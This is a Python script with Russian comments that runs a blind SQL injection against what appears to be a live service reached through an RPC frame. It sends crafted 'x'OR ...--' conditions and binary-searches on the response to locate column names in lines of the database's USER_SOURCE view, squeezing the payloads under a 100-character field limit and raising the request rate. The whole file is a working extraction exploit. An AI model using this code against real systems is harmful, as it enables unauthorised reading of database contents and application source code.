"""Позиция токена в строке USER_SOURCE — по слепому каналу.

Задача: узнать, где в строке запроса стоит имя колонки, не читая строку
целиком. Раз между соседними именами — это запятая с пробелом, поэтому по
позициям имён восстанавливается длина неназванных колонок, а длина резко
сокращает перебор имён-кандидатов.

Условие укладывается в лимит поля:
  EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=520 AND INSTR(SUBSTR(TEXT,1),'UNP') BETWEEN 20 AND 25)
— 89 знаков при лимите 100.
"""
import json
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from rpc import build_frame, session_request  # noqa: E402

inventory.GATE.rate = 600.0

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100


def truth(cond, attempts=2):
    value = PREFIX + cond + SUFFIX
    if len(value) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B)' % len(value))
    last = None
    for _ in range(attempts):
        try:
            frame = build_frame('Тест Тест Тест', value)
            st, data, _ = session_request(frame, timeout=20)
            if st != 200:
                last = 'статус %s' % st
                continue
            return b'//OK[' in data
        except Exception as exc:  # noqa: BLE001
            last = exc
    raise RuntimeError('условие не проверено (%s)' % last)


def probe_cond(line, frag):
    return ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=%d AND "
            "INSTR(SUBSTR(TEXT,1),'%s') BETWEEN %%d AND %%d)" % (line, frag))


def position(line, token, maxpos=99):
    """Позиция токена в строке (1-based) либо None.

    Условие с полным именем не помещается в лимит поля, поэтому ищется
    двухсимвольный фрагмент: у всех имён колонок он разный, а условие
    становится короче на четыре знака.
    """
    frag = token[:2]
    cond = probe_cond(line, frag)
    if len(PREFIX + cond % (1, maxpos) + SUFFIX) > LIMIT:
        raise ValueError('условие не помещается в лимит поля')
    lo, hi = 1, maxpos
    while lo < hi:
        mid = (lo + hi) // 2
        inventory.GATE.wait()
        if truth(cond % (lo, mid)):
            hi = mid
        else:
            lo = mid + 1
    inventory.GATE.wait()
    if not truth(cond % (lo, lo)):
        return None
    return lo


def has_token(line, token):
    """Есть ли токен в строке (одна проба)."""
    cond = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=%d AND "
            "INSTR(SUBSTR(TEXT,1),'%s')!=0)" % (line, token))
    if len(PREFIX + cond + SUFFIX) > LIMIT:
        raise ValueError('условие не помещается в лимит поля')
    inventory.GATE.wait()
    return truth(cond)


if __name__ == '__main__':
    line = int(sys.argv[1])
    tokens = sys.argv[2:]
    out = {}
    for token in tokens:
        try:
            out[token] = position(line, token)
        except Exception as exc:  # noqa: BLE001
            out[token] = 'ошибка: %s' % str(exc)[:60]
        print('%-16s %s' % (token, out[token]), flush=True)
    print(json.dumps(out, ensure_ascii=False))
